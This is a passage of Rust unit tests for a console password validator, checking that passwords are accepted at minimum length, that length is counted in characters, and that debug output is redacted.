            Err(ValidationError::ConsolePasswordControlChars)
        );
    }

    #[test]
    fn console_password_of_minimum_length_is_accepted() {
        let pw = ConsolePassword::parse("12345678", "12345678")
            .unwrap()
            .unwrap();
        assert_eq!(pw.expose(), "12345678");
        // Length counts characters, not bytes.
        assert!(ConsolePassword::parse("åäöåäöåä", "åäöåäöåä").is_ok());
    }

    #[test]
    fn console_password_debug_is_redacted_everywhere() {
        let pw = ConsolePassword::parse("hunter2-hunter2", "hunter2-hunter2")
            .unwrap()
            .unwrap();
        assert!(!format!("{pw:?}").contains("hunter2"));
        assert!(!format!("{:?}", Some(pw)).contains("hunter2"));
    }
}
